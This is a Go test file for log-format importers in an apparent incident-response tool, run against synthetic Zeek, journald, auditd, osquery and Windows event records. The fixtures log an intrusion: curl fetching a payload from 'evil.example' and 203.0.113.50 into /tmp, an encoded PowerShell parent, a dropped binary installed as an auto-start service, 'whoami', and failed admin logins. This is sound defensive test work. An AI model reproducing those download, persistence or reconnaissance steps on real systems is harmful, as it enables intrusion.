package telemetry

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/redrix-dev/theseus/internal/store"
)

// Every sample below is synthetic, written from the format's documentation
// (Zeek log formats, journalctl -o json, auditd raw records, osquery results
// logs, Get-WinEvent | ConvertTo-Json). 1796032800 is 2026-11-30T10:00:00Z.

type parsed struct {
	recs     []store.EvRecord
	rejected []string
}

func parseFormat(t *testing.T, format, data string) parsed {
	t.Helper()
	var out parsed
	if err := Importers[format].Parse([]byte(data), func(it RawItem) {
		if it.Err != nil {
			out.rejected = append(out.rejected, it.Ref+": "+it.Err.Error())
			return
		}
		r := Normalize(it)
		if r.SHA256 != store.RecordSHA256(it.Raw) || !strings.Contains(data, r.Raw) {
			t.Fatalf("%s %s: raw is not the original bytes: %q", format, it.Ref, r.Raw)
		}
		out.recs = append(out.recs, r)
	}); err != nil {
		t.Fatal(err)
	}
	return out
}

type want struct {
	ref, category, host, user, pid, ppid, image, cmd, src, dst, dstPort, dstHost, provider, time string
}

func check(t *testing.T, format string, r store.EvRecord, w want) {
	t.Helper()
	got := want{r.RawRef, r.Category, r.Host, r.User, r.PID, r.PPID, r.Image, r.CommandLine, r.SrcIP, r.DstIP, r.DstPort, r.DstHost, r.Provider, r.EventTime}
	if got != w {
		t.Fatalf("%s:\n got %+v\nwant %+v", format, got, w)
	}
	if w.time != "" && r.TimeConfidence != TimeExplicit {
		t.Fatalf("%s %s: time confidence %s", format, r.RawRef, r.TimeConfidence)
	}
}

const zeekConnTSV = "#separator \\x09\n#set_separator\t,\n#empty_field\t(empty)\n#unset_field\t-\n#path\tconn\n#open\t2026-11-30-10-00-00\n" +
	"#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tservice\tduration\torig_bytes\tresp_bytes\tconn_state\thistory\n" +
	"#types\ttime\tstring\taddr\tport\taddr\tport\tenum\tstring\tinterval\tcount\tcount\tstring\tstring\n" +
	"1796032810.123456\tC1a\t10.0.0.21\t49712\t203.0.113.50\t443\ttcp\tssl\t1.5\t512\t4096\tSF\tShADadFf\n" +
	"1796032811.000000\tC2b\t10.0.0.21\t49713\t198.51.100.7\t53\tudp\tdns\t-\t-\t-\tS0\tD\n" +
	"1796032812.000000\tC3c\t10.0.0.21\t49714\n" +
	"#close\t2026-11-30-11-00-00\n"

func TestZeekTSVAndJSON(t *testing.T) {
	p := parseFormat(t, "zeek", zeekConnTSV)
	if len(p.recs) != 2 || len(p.rejected) != 1 || !strings.Contains(p.rejected[0], "4 values for 13 #fields") {
		t.Fatalf("conn: %d records, rejected %v", len(p.recs), p.rejected)
	}
	check(t, "zeek conn", p.recs[0], want{ref: "line 9", category: "network_connection", src: "10.0.0.21", dst: "203.0.113.50", dstPort: "443", provider: "zeek:conn", time: "2026-11-30T10:00:10.123456Z"})

	js := `{"ts":1796032812.5,"uid":"C4d","id.orig_h":"10.0.0.21","id.orig_p":49713,"id.resp_h":"198.51.100.7","id.resp_p":53,"proto":"udp","query":"update.example.net","qtype_name":"A","answers":["203.0.113.50"]}` + "\n" +
		`{"ts":"2026-11-30T10:00:13.000000Z","uid":"C5e","id.orig_h":"10.0.0.22","id.orig_p":50000,"id.resp_h":"203.0.113.50","id.resp_p":80,"method":"GET","host":"evil.example","uri":"/payload","user_agent":"curl"}` + "\n"
	p = parseFormat(t, "zeek", js)
	check(t, "zeek dns", p.recs[0], want{ref: "line 1", category: "dns_query", src: "10.0.0.21", dst: "198.51.100.7", dstPort: "53", dstHost: "update.example.net", provider: "zeek:dns", time: "2026-11-30T10:00:12.5Z"})
	// The HTTP Host header is a destination name, never the record's host.
	check(t, "zeek http", p.recs[1], want{ref: "line 2", category: "http_request", src: "10.0.0.22", dst: "203.0.113.50", dstPort: "80", dstHost: "evil.example", provider: "zeek:http", time: "2026-11-30T10:00:13Z"})

	if p := parseFormat(t, "zeek", "1796032810.1\tC1a\n"); len(p.rejected) != 1 || !strings.Contains(p.rejected[0], "before any #fields") {
		t.Fatalf("headerless TSV: %+v", p)
	}
}

func TestJournaldExport(t *testing.T) {
	data := `{"__CURSOR":"s=a1;i=1","__REALTIME_TIMESTAMP":"1796032815000000","_HOSTNAME":"lnx01","SYSLOG_IDENTIFIER":"sshd","_COMM":"sshd","_EXE":"/usr/sbin/sshd","_CMDLINE":"sshd: bob [priv]","_PID":"2201","_UID":"0","MESSAGE":"Accepted publickey for bob from 10.0.0.99 port 51122 ssh2: ED25519 SHA256:abc","PRIORITY":"6"}` + "\n" +
		`{"__CURSOR":"s=a1;i=2","__REALTIME_TIMESTAMP":"1796032816000000","_HOSTNAME":"lnx01","SYSLOG_IDENTIFIER":"sshd","_PID":"2202","MESSAGE":"Failed password for invalid user admin from 203.0.113.9 port 40022 ssh2"}` + "\n" +
		`{"__CURSOR":"s=a1;i=3","__REALTIME_TIMESTAMP":"1796032817000000","_HOSTNAME":"lnx01","SYSLOG_IDENTIFIER":"CRON","_PID":"2300","_UID":"0","MESSAGE":"Accepted publickey for root from 1.2.3.4 port 1 ssh2"}` + "\n" +
		`{"__CURSOR":"s=a1;i=4","__REALTIME_TIMESTAMP":"1796032818000000","_HOSTNAME":"lnx01","SYSLOG_IDENTIFIER":"app","MESSAGE":[72,105]}` + "\n" +
		"not json\n"
	p := parseFormat(t, "journald", data)
	if len(p.recs) != 4 || len(p.rejected) != 1 {
		t.Fatalf("%d records, rejected %v", len(p.recs), p.rejected)
	}
	check(t, "sshd accepted", p.recs[0], want{ref: "line 1", category: "logon", host: "lnx01", user: "bob", pid: "2201", image: "/usr/sbin/sshd", cmd: "sshd: bob [priv]", src: "10.0.0.99", provider: "journald:sshd", time: "2026-11-30T10:00:15Z"})
	check(t, "sshd failed", p.recs[1], want{ref: "line 2", category: "logon_failed", host: "lnx01", user: "admin", pid: "2202", src: "203.0.113.9", provider: "journald:sshd", time: "2026-11-30T10:00:16Z"})
	// The same words from another program are only text: no logon, no user.
	check(t, "cron text", p.recs[2], want{ref: "line 3", host: "lnx01", pid: "2300", provider: "journald:CRON", time: "2026-11-30T10:00:17Z"})
}

const auditLog = "type=SYSCALL msg=audit(1796032820.100:4711): arch=c000003e syscall=59 success=yes exit=0 a0=55d1 a1=55d2 a2=55d3 a3=0 items=2 ppid=2201 pid=2301 auid=1000 uid=0 gid=0 tty=pts0 ses=3 comm=\"curl\" exe=\"/usr/bin/curl\" key=\"exec\"\x1dARCH=x86_64 SYSCALL=execve AUID=\"bob\" UID=\"root\"\n" +
	"type=EXECVE msg=audit(1796032820.100:4711): argc=3 a0=\"curl\" a1=\"-s\" a2=687474703A2F2F3230332E302E3131332E35302F7061796C6F6164\n" +
	"type=CWD msg=audit(1796032820.100:4711): cwd=\"/tmp\"\n" +
	"type=PROCTITLE msg=audit(1796032820.100:4711): proctitle=6375726C002D73\n" +
	"type=USER_LOGIN msg=audit(1796032830.000:4720): pid=2201 uid=0 auid=1000 ses=3 msg='op=login id=1000 exe=\"/usr/sbin/sshd\" hostname=10.0.0.99 addr=10.0.0.99 terminal=ssh res=success'\x1dUID=\"root\" AUID=\"bob\" ID=\"bob\"\n" +
	"node=lnx02 type=USER_LOGIN msg=audit(1796032831.000:4721): pid=3301 uid=0 auid=4294967295 ses=4294967295 msg='op=login acct=\"admin\" exe=\"/usr/sbin/sshd\" hostname=? addr=203.0.113.9 terminal=ssh res=failed'\n" +
	"this is not an audit record\n"

func TestAuditdGroupsEventLines(t *testing.T) {
	p := parseFormat(t, "auditd", auditLog)
	if len(p.recs) != 3 || len(p.rejected) != 1 {
		t.Fatalf("%d records, rejected %v", len(p.recs), p.rejected)
	}
	exec := p.recs[0]
	check(t, "auditd execve", exec, want{ref: "lines 1-4", category: "process_creation", user: "bob", pid: "2301", ppid: "2201", image: "/usr/bin/curl", cmd: "curl -s http://203.0.113.50/payload", provider: "auditd", time: "2026-11-30T10:00:20.1Z"})
	if exec.OriginalID != "1796032820.100:4711" || !strings.Contains(exec.Raw, "type=PROCTITLE") || !strings.HasPrefix(exec.Raw, "type=SYSCALL") {
		t.Fatalf("grouping: %q %q", exec.OriginalID, exec.Raw)
	}
	check(t, "auditd login", p.recs[1], want{ref: "line 5", category: "logon", user: "bob", pid: "2201", image: "/usr/sbin/sshd", src: "10.0.0.99", provider: "auditd", time: "2026-11-30T10:00:30Z"})
	check(t, "auditd failed", p.recs[2], want{ref: "line 6", category: "logon_failed", host: "lnx02", user: "admin", pid: "3301", image: "/usr/sbin/sshd", src: "203.0.113.9", provider: "auditd", time: "2026-11-30T10:00:31Z"})
}

func TestOsqueryDifferentialResults(t *testing.T) {
	data := `{"name":"pack_ir_process_events","hostIdentifier":"lnx01","calendarTime":"Mon Nov 30 10:00:45 2026 UTC","unixTime":1796032845,"epoch":0,"counter":0,"numerics":false,"columns":{"pid":"2401","parent":"2301","path":"/tmp/x","cmdline":"/tmp/x -d","syscall":"execve","time":"1796032840","auid":"1000"},"action":"added"}` + "\n" +
		`{"name":"pack_ir_sockets","hostIdentifier":"lnx01","unixTime":1796032850,"columns":{"pid":"2401","path":"/tmp/x","remote_address":"203.0.113.50","remote_port":"443","local_address":"10.0.0.31","local_port":"50111"},"action":"added"}` + "\n" +
		`{"name":"pack_ir_processes","hostIdentifier":"lnx01","unixTime":1796032855,"columns":{"pid":"2401","path":"/tmp/x","cmdline":"/tmp/x -d"},"action":"removed"}` + "\n" +
		`{"name":"pack_ir_listening","hostIdentifier":"lnx01","unixTime":1796032860,"snapshot":[{"pid":"1","port":"22"},{"pid":"2","port":"80"}],"action":"snapshot"}` + "\n"
	p := parseFormat(t, "osquery", data)
	if len(p.recs) != 3 || len(p.rejected) != 1 || !strings.Contains(p.rejected[0], "snapshot") {
		t.Fatalf("%d records, rejected %v", len(p.recs), p.rejected)
	}
	// An evented table carries the event's own time, not the query's.
	check(t, "osquery exec", p.recs[0], want{ref: "line 1", category: "process_creation", host: "lnx01", pid: "2401", ppid: "2301", image: "/tmp/x", cmd: "/tmp/x -d", provider: "osquery:pack_ir_process_events", time: "2026-11-30T10:00:40Z"})
	check(t, "osquery socket", p.recs[1], want{ref: "line 2", category: "network_connection", host: "lnx01", pid: "2401", image: "/tmp/x", src: "10.0.0.31", dst: "203.0.113.50", dstPort: "443", provider: "osquery:pack_ir_sockets", time: "2026-11-30T10:00:50Z"})
	if p.recs[2].Category != "" || p.recs[2].EventCode != "removed" {
		t.Fatalf("a removed row got a category: %+v", p.recs[2])
	}
}

const winEvents = `[
 {"Id":1,"ProviderName":"Microsoft-Windows-Sysmon","MachineName":"WS01.corp.example","RecordId":1201,"TimeCreated":"/Date(1796032860000)/",
  "Message":"Process Create:\r\nRuleName: -\r\nUtcTime: 2026-11-30 10:01:00.000\r\nProcessId: 4520\r\nImage: C:\\Users\\bob\\AppData\\Local\\Temp\\upd.exe\r\nCommandLine: upd.exe -k\r\nUser: CORP\\bob\r\nHashes: SHA256=AB12\r\nParentProcessId: 4412\r\nParentImage: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\r\nParentCommandLine: powershell -enc AAA"},
 {"Id":4624,"ProviderName":"Microsoft-Windows-Security-Auditing","MachineName":"WS01.corp.example","RecordId":88001,"TimeCreated":"/Date(1796032870000)/",
  "Message":"An account was successfully logged on.\r\n\r\nSubject:\r\n\tSecurity ID:\t\tS-1-5-18\r\n\tAccount Name:\t\tWS01$\r\n\r\nLogon Information:\r\n\tLogon Type:\t\t3\r\n\r\nNew Logon:\r\n\tSecurity ID:\t\tS-1-5-21-1\r\n\tAccount Name:\t\tbob\r\n\r\nNetwork Information:\r\n\tWorkstation Name:\tWS09\r\n\tSource Network Address:\t10.0.0.99\r\n\tSource Port:\t\t51515"},
 {"Id":4688,"ProviderName":"Microsoft-Windows-Security-Auditing","MachineName":"WS01.corp.example","RecordId":88002,"TimeCreated":"/Date(1796032880000)/",
  "Message":"A new process has been created.\r\n\r\nCreator Subject:\r\n\tSecurity ID:\t\tS-1-5-21-1\r\n\tAccount Name:\t\tbob\r\n\r\nProcess Information:\r\n\tNew Process ID:\t\t0x11b0\r\n\tNew Process Name:\tC:\\Windows\\System32\\cmd.exe\r\n\tCreator Process ID:\t0x11a8\r\n\tCreator Process Name:\tC:\\Users\\bob\\AppData\\Local\\Temp\\upd.exe\r\n\tProcess Command Line:\tcmd /c whoami"},
 {"Id":7045,"ProviderName":"Service Control Manager","MachineName":"WS01.corp.example","RecordId":5001,"TimeCreated":"/Date(1796032890000)/",
  "Message":"A service was installed in the system.\r\n\r\nService Name:  Updater\r\nService File Name:  C:\\ProgramData\\upd.exe\r\nService Type:  user mode service\r\nService Start Type:  auto start"},
 {"Id":1,"ProviderName":"Some-Other-Provider","MachineName":"WS01.corp.example","RecordId":7,"TimeCreated":"/Date(1796032895000)/","Message":"Image: C:\\fake.exe\r\nProcessId: 1"}
]`

func TestGetWinEventJSON(t *testing.T) {
	p := parseFormat(t, "winevent-json", winEvents)
	if len(p.recs) != 5 || len(p.rejected) != 0 {
		t.Fatalf("%d records, rejected %v", len(p.recs), p.rejected)
	}
	check(t, "sysmon 1", p.recs[0], want{ref: "element 1", category: "process_creation", host: "WS01.corp.example", user: `CORP\bob`, pid: "4520", ppid: "4412",
		image: `C:\Users\bob\AppData\Local\Temp\upd.exe`, cmd: "upd.exe -k", provider: "Microsoft-Windows-Sysmon", time: "2026-11-30T10:01:00Z"})
	if p.recs[0].ParentCommandLine != "powershell -enc AAA" || p.recs[0].FileHash != "SHA256=AB12" || p.recs[0].EventCode != "1" || p.recs[0].OriginalID != "1201" {
		t.Fatalf("sysmon detail: %+v", p.recs[0])
	}
	// The machine account in Subject is not the user who logged on.
	check(t, "4624", p.recs[1], want{ref: "element 2", category: "logon", host: "WS01.corp.example", user: "bob", src: "10.0.0.99", provider: "Microsoft-Windows-Security-Auditing", time: "2026-11-30T10:01:10Z"})
	check(t, "4688", p.recs[2], want{ref: "element 3", category: "process_creation", host: "WS01.corp.example", user: "bob", pid: "4528", ppid: "4520",
		image: `C:\Windows\System32\cmd.exe`, cmd: "cmd /c whoami", provider: "Microsoft-Windows-Security-Auditing", time: "2026-11-30T10:01:20Z"})
	check(t, "7045", p.recs[3], want{ref: "element 4", category: "service_installed", host: "WS01.corp.example", image: `C:\ProgramData\upd.exe`, provider: "Service Control Manager", time: "2026-11-30T10:01:30Z"})
	// An unknown provider's message is not read as Sysmon's.
	check(t, "other", p.recs[4], want{ref: "element 5", host: "WS01.corp.example", provider: "Some-Other-Provider", time: "2026-11-30T10:01:35Z"})

	// One object, and one object per line, are read too.
	if p := parseFormat(t, "winevent-json", `{"Id":7045,"ProviderName":"Service Control Manager","MachineName":"WS02","TimeCreated":"/Date(1796032890000)/","Message":"Service File Name:  C:\\x.exe"}`); len(p.recs) != 1 || p.recs[0].Image != `C:\x.exe` {
		t.Fatalf("single object: %+v", p)
	}
}

// A generic JSONL record cannot reach the strict mapping: fields named like
// the mapping are only fields.
func TestMappingIsTheAdaptersOnly(t *testing.T) {
	p := parseFormat(t, "jsonl", `{"mapped":{"host":"DC01"},"Computer":"WS01","dst_host":"x.example"}`+"\n")
	if p.recs[0].Host != "WS01" {
		t.Fatalf("host %q", p.recs[0].Host)
	}
}

// A collector can tail the line formats, and an import through the store
// keeps the adapter's descriptor visible on the source.
func TestFormatsImportAndTail(t *testing.T) {
	db := newDB(t)
	for _, f := range []struct{ format, data string }{{"zeek", zeekConnTSV}, {"auditd", auditLog}, {"winevent-json", winEvents}} {
		res, err := Import(db, ImportRequest{ProjectID: "p", Name: "s-" + strings.ReplaceAll(f.format, "-", ""), Format: f.format, FileName: "x", Data: []byte(f.data), Grant: true, Actor: "test"})
		if err != nil || res.Source.Records == 0 {
			t.Fatalf("%s: %+v %v", f.format, res, err)
		}
	}
	inbox := t.TempDir()
	_ = os.WriteFile(filepath.Join(inbox, "j.json"), []byte(`{"__REALTIME_TIMESTAMP":"1796032815000000","_HOSTNAME":"lnx01","SYSLOG_IDENTIFIER":"sshd","MESSAGE":"Accepted password for bob from 10.0.0.99 port 1 ssh2"}`+"\n"), 0o600)
	c, err := db.CreateCollector(store.Collector{ProjectID: "p", Source: "tail-j", Format: "journald", Path: "j.json"}, "", true, "operator", "t")
	if err != nil {
		t.Fatal(err)
	}
	if n, err := PollCollector(db, inbox, c, 1000); err != nil || n != 1 {
		t.Fatalf("tail: %d %v", n, err)
	}
	r, _ := db.EvRecord("p", "ev:tail-j:1")
	if r.Category != "logon" || r.User != "bob" {
		t.Fatalf("tailed journald: %+v", r)
	}
	for _, id := range FormatIDs {
		if d := Importers[id].Descriptor(); d.ID != id || d.Validated == "" {
			t.Fatalf("descriptor %s: %+v", id, d)
		}
	}
}
